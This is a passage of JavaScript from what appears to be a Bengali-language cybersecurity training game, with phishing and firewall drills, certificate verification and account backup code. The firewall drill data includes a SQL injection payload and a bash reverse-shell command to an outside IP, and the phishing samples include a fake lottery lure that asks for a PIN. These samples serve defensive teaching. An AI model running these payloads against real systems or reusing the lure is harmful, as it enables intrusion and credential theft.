    reason: 'অফিসিয়াল cloudflare.com ডোমেইন এবং কোনো পাসওয়ার্ড/OTP চাওয়া হয়নি।'
  },
  {
    sender: 'winner@nagad-prize-bd.top',
    subject: 'অভিনন্দন! আপনি ৫০,০০০ টাকা লটারি জিতেছেন!',
    body: 'টাকা রিসিভ করতে আপনার Nagad অ্যাকাউন্ট ব্যালেন্সসহ পিন দিয়ে ফর্ম পূরণ করুন।',
    url: 'http://nagad-prize-bd.top/claim-bonus',
    isPhish: true,
    reason: 'ফেক লটারির প্রলোভন, অবিশ্বস্ত .top ডোমেইন ও পিন চুরির চেষ্টা।'
  }
];

const FIREWALL_PACKETS = [
  { src: '185.220.101.45', port: '443', proto: 'HTTPS', payload: 'GET /api/login?user=admin\' UNION SELECT username,pinHash FROM users--', action: 'DROP', reason: 'SQL Injection পেলোড (UNION SELECT) শনাক্ত হয়েছে — অবিলম্বে DROP করতে হবে!' },
  { src: '103.145.72.18', port: '443', proto: 'HTTPS', payload: 'GET /index.html HTTP/2 (TLS 1.3 Valid Certificate)', action: 'ALLOW', reason: 'স্বাভাবিক এনক্রিপ্টেড HTTPS ওয়েব রিকোয়েস্ট।' },
  { src: '45.155.205.91', port: '22', proto: 'SSH', payload: '480 failed password attempts for user "root" in 15 seconds', action: 'DROP', reason: 'SSH Brute-Force অ্যাটাক — IP ব্লক (DROP) করা জরুরি!' },
  { src: '192.168.1.50', port: '53', proto: 'DNS/UDP', payload: 'Standard DNS A-record query for github.com', action: 'ALLOW', reason: 'নিরাপদ লোকাল নেটওয়ার্ক DNS রিজলভ রিকোয়েস্ট।' },
  { src: '91.240.118.22', port: '4444', proto: 'TCP', payload: 'Outbound shell beacon: /bin/sh -i >& /dev/tcp/91.240.118.22/4444 0>&1', action: 'DROP', reason: 'Meterpreter / Bash Reverse Shell ট্র্যাফিক! পোর্ট 4444 C2 কমিউনিকেশন।' },
  { src: '172.16.0.12', port: '8080', proto: 'HTTP', payload: 'POST /api/health-check { "status": "ok" } (Internal Monitoring)', action: 'ALLOW', reason: 'অভ্যন্তরীণ হেলথ-চেক মনিটরিং ট্র্যাফিক।' }
];

let labState = {
  phishIndex: 0,
  phishScore: 0,
  phishLocked: false,
  fwIndex: 0,
  fwScore: 0,
  fwLocked: false
};

function initLabsView() {
  startPhishingLab();
  startFirewallLab();
}

function switchLabSimulator(mode) {
  sounds.click();
  const isPhish = mode === 'phishing';
  document.getElementById('labPhishingPanel').classList.toggle('hidden', !isPhish);
  document.getElementById('labFirewallPanel').classList.toggle('hidden', isPhish);
  document.getElementById('labModePhishBtn').className = isPhish
    ? 'px-3.5 py-2 rounded-xl bg-cyan-500 text-slate-950 font-bold'
    : 'px-3.5 py-2 rounded-xl bg-slate-900 border border-slate-700 text-slate-300 font-bold';
  document.getElementById('labModeFirewallBtn').className = !isPhish
    ? 'px-3.5 py-2 rounded-xl bg-emerald-500 text-slate-950 font-bold'
    : 'px-3.5 py-2 rounded-xl bg-slate-900 border border-slate-700 text-slate-300 font-bold';
}

function startPhishingLab() {
  labState.phishIndex = 0;
  labState.phishScore = 0;
  labState.phishLocked = false;
  const ctrl = document.getElementById('phishControls');
  const fin = document.getElementById('phishFinishBox');
  const fb = document.getElementById('phishFeedbackBox');
  if (ctrl) ctrl.classList.remove('hidden');
  if (fin) fin.classList.add('hidden');
  if (fb) fb.classList.add('hidden');
  renderPhishingRound();
}

function renderPhishingRound() {
  const item = PHISHING_SAMPLES[labState.phishIndex];
  if (!item) return;
  document.getElementById('phishRoundBadge').textContent = `Round ${labState.phishIndex + 1} / ${PHISHING_SAMPLES.length}`;
  document.getElementById('phishScoreBadge').textContent = `Score: ${labState.phishScore}`;
  document.getElementById('phishSender').textContent = item.sender;
  document.getElementById('phishSubject').textContent = item.subject;
  document.getElementById('phishBody').textContent = item.body;
  document.getElementById('phishHoverUrl').textContent = item.url;
}

async function answerPhishingRound(guessPhish) {
  if (labState.phishLocked) return;
  labState.phishLocked = true;
  const item = PHISHING_SAMPLES[labState.phishIndex];
  const fb = document.getElementById('phishFeedbackBox');
  const isRight = guessPhish === item.isPhish;

  if (isRight) {
    labState.phishScore++;
    sounds.correct();
    fb.className = 'p-3 rounded-xl border border-emerald-500/40 bg-emerald-500/10 text-emerald-300 text-xs';
    fb.textContent = `✅ সঠিক বিশ্লেষণ! ${item.reason}`;
  } else {
    sounds.wrong();
    fb.className = 'p-3 rounded-xl border border-rose-500/40 bg-rose-500/10 text-rose-300 text-xs';
    fb.textContent = `❌ ভুল হয়েছে! ${item.reason}`;
  }
  fb.classList.remove('hidden');
  document.getElementById('phishScoreBadge').textContent = `Score: ${labState.phishScore}`;

  setTimeout(async () => {
    labState.phishIndex++;
    labState.phishLocked = false;
    if (labState.phishIndex >= PHISHING_SAMPLES.length) {
      document.getElementById('phishControls').classList.add('hidden');
      document.getElementById('phishFinishBox').classList.remove('hidden');
      const earnedXp = labState.phishScore * 12;
      const unlockBadge = labState.phishScore >= 4 ? 'phish_slayer' : null;
      await awardServerOrLocalBonus({ xpEarned: earnedXp, badgeId: unlockBadge });
      if (unlockBadge) triggerConfetti();
      document.getElementById('phishSummaryText').textContent =
        `🎯 ড্রিল সম্পন্ন! স্কোর: ${labState.phishScore}/${PHISHING_SAMPLES.length} (+${earnedXp} XP${unlockBadge ? ' + 🕵️ Phish Slayer ব্যাজ আনলকড!' : ''})`;
    } else {
      fb.classList.add('hidden');
      renderPhishingRound();
    }
  }, 1400);
}

function startFirewallLab() {
  labState.fwIndex = 0;
  labState.fwScore = 0;
  labState.fwLocked = false;
  const ctrl = document.getElementById('fwControls');
  const fin = document.getElementById('fwFinishBox');
  const fb = document.getElementById('fwFeedbackBox');
  if (ctrl) ctrl.classList.remove('hidden');
  if (fin) fin.classList.add('hidden');
  if (fb) fb.classList.add('hidden');
  renderFirewallRound();
}

function renderFirewallRound() {
  const pkt = FIREWALL_PACKETS[labState.fwIndex];
  if (!pkt) return;
  document.getElementById('fwRoundBadge').textContent = `Packet ${labState.fwIndex + 1} / ${FIREWALL_PACKETS.length}`;
  document.getElementById('fwScoreBadge').textContent = `Score: ${labState.fwScore}`;
  document.getElementById('fwSrcIp').textContent = pkt.src;
  document.getElementById('fwDestPort').textContent = pkt.port;
  document.getElementById('fwProtocol').textContent = pkt.proto;
  document.getElementById('fwPayload').textContent = pkt.payload;
}

async function answerFirewallRound(choice) {
  if (labState.fwLocked) return;
  labState.fwLocked = true;
  const pkt = FIREWALL_PACKETS[labState.fwIndex];
  const fb = document.getElementById('fwFeedbackBox');
  const isRight = choice === pkt.action;

  if (isRight) {
    labState.fwScore++;
    sounds.correct();
    fb.className = 'p-3 rounded-xl border border-emerald-500/40 bg-emerald-500/10 text-emerald-300 text-xs';
    fb.textContent = `✅ সঠিক ফায়ারওয়াল রুল (${pkt.action})! ${pkt.reason}`;
  } else {
    sounds.wrong();
    fb.className = 'p-3 rounded-xl border border-rose-500/40 bg-rose-500/10 text-rose-300 text-xs';
    fb.textContent = `❌ ভুল রুল! সঠিক অ্যাকশন ছিল ${pkt.action}। ${pkt.reason}`;
  }
  fb.classList.remove('hidden');
  document.getElementById('fwScoreBadge').textContent = `Score: ${labState.fwScore}`;

  setTimeout(async () => {
    labState.fwIndex++;
    labState.fwLocked = false;
    if (labState.fwIndex >= FIREWALL_PACKETS.length) {
      document.getElementById('fwControls').classList.add('hidden');
      document.getElementById('fwFinishBox').classList.remove('hidden');
      const earnedXp = labState.fwScore * 10;
      const unlockBadge = labState.fwScore >= 5 ? 'firewall_guardian' : null;
      await awardServerOrLocalBonus({ xpEarned: earnedXp, badgeId: unlockBadge });
      if (unlockBadge) triggerConfetti();
      document.getElementById('fwSummaryText').textContent =
        `🛡️ ফায়ারওয়াল সিমুলেশন সম্পন্ন! স্কোর: ${labState.fwScore}/${FIREWALL_PACKETS.length} (+${earnedXp} XP${unlockBadge ? ' + 🧱 Firewall Guardian ব্যাজ আনলকড!' : ''})`;
    } else {
      fb.classList.add('hidden');
      renderFirewallRound();
    }
  }, 1400);
}

function escapeHtmlSafe(str) {
  return String(str || '').replace(/[&<>"']/g, (ch) => ({
    '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
  }[ch]));
}

// ============ PUBLIC CERTIFICATE VERIFICATION ============
async function verifyCertificateByCode(certId) {
  const modal = document.getElementById('verifyCertModal');
  const box = document.getElementById('verifyCertContent');
  if (!modal || !box) return;
  const safeCertId = escapeHtmlSafe(certId);
  modal.classList.remove('hidden');
  box.innerHTML = `<div class="text-cyan-400 py-4">🔍 Verifying Credential ${safeCertId}...</div>`;

  let certData = null;
  try {
    const res = await fetch(API_BASE + `/api/cyber/certificate/verify/${encodeURIComponent(certId.trim())}`);
    if (res.ok) certData = await res.json();
  } catch (e) {}

  if (!certData && activeCertificateData && activeCertificateData.certId === certId.trim().toUpperCase()) {
    certData = activeCertificateData;
  }

  if (certData && certData.username) {
    sounds.correct();
    box.innerHTML = `
      <div class="text-4xl">✅</div>
      <div class="font-orbitron font-extrabold text-base text-emerald-400">VERIFIED SENTINELX CREDENTIAL</div>
      <div class="bg-slate-950 border border-emerald-500/40 rounded-xl p-4 text-left space-y-1.5 text-xs">
        <div><span class="text-slate-500">Credential ID:</span> <strong class="text-cyan-300 font-orbitron">${escapeHtmlSafe(certData.certId)}</strong></div>
        <div><span class="text-slate-500">Operative:</span> <strong class="text-white">${escapeHtmlSafe(certData.username)}</strong></div>
        <div><span class="text-slate-500">Rank:</span> <strong class="text-amber-300">${escapeHtmlSafe(certData.rank)}</strong></div>
        <div><span class="text-slate-500">Institution:</span> <span class="text-slate-200">${escapeHtmlSafe(certData.institution)}</span></div>
        <div><span class="text-slate-500">Division:</span> <span class="text-slate-200">${escapeHtmlSafe(certData.division)}</span></div>
        <div><span class="text-slate-500">XP / Trophies:</span> <span class="text-cyan-400">${Number(certData.xp) || 0} XP</span> • <span class="text-amber-400">${Number(certData.trophies) || 100} 🏆</span></div>
      </div>
      <button onclick="closeVerifyCertModal()" class="w-full py-2 rounded-xl bg-emerald-500 text-slate-950 font-bold">Done</button>
    `;
  } else {
    sounds.wrong();
    box.innerHTML = `
      <div class="text-4xl">⚠️</div>
      <div class="font-orbitron font-bold text-base text-rose-400">CREDENTIAL NOT FOUND</div>
      <p class="text-slate-400 text-xs">Credential ID <strong class="text-white">${safeCertId}</strong> সার্ভারে পাওয়া যায়নি অথবা এটি সঠিক ফরম্যাটে নেই।</p>
      <button onclick="closeVerifyCertModal()" class="w-full py-2 rounded-xl bg-slate-800 text-slate-200 font-bold">Close</button>
    `;
  }
}

function handleVerifyCertificateSubmit(e) {
  e.preventDefault();
  const val = document.getElementById('verifyCertInput').value.trim();
  if (val) verifyCertificateByCode(val);
}

function closeVerifyCertModal() {
  const modal = document.getElementById('verifyCertModal');
  if (modal) modal.classList.add('hidden');
}

// ============ ACCOUNT VAULT EXPORT / IMPORT BACKUP ============
function downloadVaultBackup() {
  sounds.click();
  if (!state.account.username || state.account.username.startsWith('Guest_')) {
    alert('ব্যাকআপ ডাউনলোড করতে প্রথমে একটি অ্যাকাউন্ট তৈরি বা লগইন করুন!');
    return;
  }
  const vault = getLocalAccountVault();
  const key = state.account.username.toLowerCase();
  const vaultItem = vault[key];
  const mergedProfile = {
    ...(vaultItem && vaultItem.profile ? vaultItem.profile : {}),
    username: state.account.username,
    gender: state.account.gender,
    avatar: state.account.avatar,
    division: state.account.division,
    institution: state.account.institution,
    xp: state.account.xp,
    trophies: state.account.trophies,
    rank: state.account.rank,
    level4Completed: state.account.level4Completed,
    completedMissions: state.account.completedMissions,
    streak: state.account.streak,
    battles: state.account.battles,
    badges: state.account.badges,
    lastDailyChallengeDate: state.account.lastDailyChallengeDate
  };
  if (vaultItem && vaultItem.pin) mergedProfile.pin = vaultItem.pin;
  const payload = {
    version: 'cybergames-vault-v1',
    exportedAt: new Date().toISOString(),
    account: mergedProfile
  };
  const blob = new Blob([JSON.stringify(payload, null, 2)], { type: 'application/json' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = `CyberGameS-Backup-${state.account.username}.json`;
  a.click();
  URL.revokeObjectURL(url);
}

async function handleImportVaultFile(file) {
  if (!file) return;
  try {
    const text = await file.text();
    const parsed = JSON.parse(text);
    const rawEntry = parsed.account || parsed;
    const flatAccount = (rawEntry && rawEntry.profile)
      ? { ...rawEntry.profile, username: rawEntry.profile.username || rawEntry.username, pin: rawEntry.pin }
      : rawEntry;
    if (!flatAccount || !flatAccount.username) {
      throw new Error('অকার্যকর ব্যাকআপ ফাইল! সঠিক CyberGameS-Backup-*.json ফাইল দিন।');
    }

    saveAccountToLocalVault(flatAccount, flatAccount.pin || undefined);
    try {
      const res = await fetch(API_BASE + '/api/cyber/vault/restore', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(flatAccount)
      });
      const data = await res.json();
      if (data.success && data.profile) {
        applySignedInProfile(data.profile);
        alert(`✅ ${data.profile.username} অ্যাকাউন্ট সফলভাবে ইম্পোর্ট ও রিস্টোর হয়েছে!`);
        return;
      }
    } catch (e) {}

    applySignedInProfile(flatAccount);
    alert(`✅ ${flatAccount.username} লোকাল মোডে ইম্পোর্ট হয়েছে!`);
  } catch (err) {
    alert(err.message || 'ব্যাকআপ ফাইল ইম্পোর্ট ব্যর্থ হয়েছে।');
  }
}

// Explicit Window Exports for 100% Reliable HTML onclick Binding
if (typeof window !== 'undefined') {
  window.toggleAudio = toggleAudio;
  window.openProfileTab = openProfileTab;
  window.switchMainTab = switchMainTab;
  window.instantUnlockCombatLicense = instantUnlockCombatLicense;
  window.startQuickMatch = startQuickMatch;
  window.createPrivateRoom = createPrivateRoom;
  window.joinPrivateRoom = joinPrivateRoom;
  window.sendQuickTaunt = sendQuickTaunt;
  window.handleSendBattleChat = handleSendBattleChat;
  window.submitCombatMove = submitCombatMove;
  window.returnToArenaLobby = returnToArenaLobby;
  window.openAuthModal = openAuthModal;
  window.closeAuthModal = closeAuthModal;
  window.continueAsGuest = continueAsGuest;
  window.switchAuthTab = switchAuthTab;
  window.selectAuthGender = selectAuthGender;
  window.handleAuthPhotoUploaded = handleAuthPhotoUploaded;
  window.chooseAuthAvatar = chooseAuthAvatar;
  window.handleRegisterSubmit = handleRegisterSubmit;
  window.handleLoginSubmit = handleLoginSubmit;
  window.triggerProfilePhotoPicker = triggerProfilePhotoPicker;
  window.handleProfilePhotoSelected = handleProfilePhotoSelected;
  window.toggleUserGender = toggleUserGender;
  window.handlePlayerSearch = handlePlayerSearch;
  window.openDossierModal = openDossierModal;
  window.closeDossierModal = closeDossierModal;
  window.challengeDossierPlayer = challengeDossierPlayer;
  window.toggleLeaderboardType = toggleLeaderboardType;
  window.fetchTrophyLeaderboard = fetchTrophyLeaderboard;
  window.generateHackerBadge = generateHackerBadge;
  window.closeBadgeModal = closeBadgeModal;
  window.downloadIdBadge = downloadIdBadge;
  window.shareIdBadge = shareIdBadge;
  window.openTrainingMission = openTrainingMission;
  window.closeTrainingModal = closeTrainingModal;
  window.submitTrainingAnswer = submitTrainingAnswer;
  window.useTrainingHint = useTrainingHint;
  window.proceedNextTrainingNode = proceedNextTrainingNode;
  window.switchCommsChannel = switchCommsChannel;
  window.refreshGlobalComms = refreshGlobalComms;
  window.handleSendGlobalComms = handleSendGlobalComms;
  window.sendQuickGlobalChip = sendQuickGlobalChip;
  window.openDirectChatWithUser = openDirectChatWithUser;
  window.handleSendDirectComms = handleSendDirectComms;
  window.challengeDirectChatUser = challengeDirectChatUser;
  window.refreshConnectionsList = refreshConnectionsList;
  window.toggleConnectionWithUser = toggleConnectionWithUser;
  window.toggleDossierConnection = toggleDossierConnection;
  window.openDirectCommsFromDossier = openDirectCommsFromDossier;
  window.selectRecoveryMethod = selectRecoveryMethod;
  window.fetchRecoveryQuestion = fetchRecoveryQuestion;
  window.handleRecoverySubmit = handleRecoverySubmit;
  window.showRecoveryKeyModal = showRecoveryKeyModal;
  window.closeRecoveryKeyModal = closeRecoveryKeyModal;
  window.copyRecoveryKey = copyRecoveryKey;
  window.initTerminal = initTerminal;
  window.clearTerminalScreen = clearTerminalScreen;
  window.runTerminalQuick = runTerminalQuick;
  window.handleTerminalSubmit = handleTerminalSubmit;
  window.openStreakModal = openStreakModal;
  window.closeStreakModal = closeStreakModal;
  window.claimDailyStreakAction = claimDailyStreakAction;
  window.openCertificateModal = openCertificateModal;
  window.closeCertificateModal = closeCertificateModal;
  window.downloadOfficialCertificate = downloadOfficialCertificate;
  window.shareCertificateLinkedIn = shareCertificateLinkedIn;
  window.copyCertVerificationLink = copyCertVerificationLink;
  window.handleLogOut = handleLogOut;
  window.fillSavedVaultAccount = fillSavedVaultAccount;
  window.openInstallModal = openInstallModal;
  window.closeInstallModal = closeInstallModal;
  window.switchInstallTab = switchInstallTab;
  window.triggerDirectInstall = triggerDirectInstall;
  window.dismissTrainingInstallBanner = dismissTrainingInstallBanner;
  window.answerDailyThreat = answerDailyThreat;
  window.switchLabSimulator = switchLabSimulator;
  window.startPhishingLab = startPhishingLab;
  window.answerPhishingRound = answerPhishingRound;
  window.startFirewallLab = startFirewallLab;
  window.answerFirewallRound = answerFirewallRound;
  window.verifyCertificateByCode = verifyCertificateByCode;
  window.handleVerifyCertificateSubmit = handleVerifyCertificateSubmit;
  window.closeVerifyCertModal = closeVerifyCertModal;
  window.downloadVaultBackup = downloadVaultBackup;
  window.handleImportVaultFile = handleImportVaultFile;
}
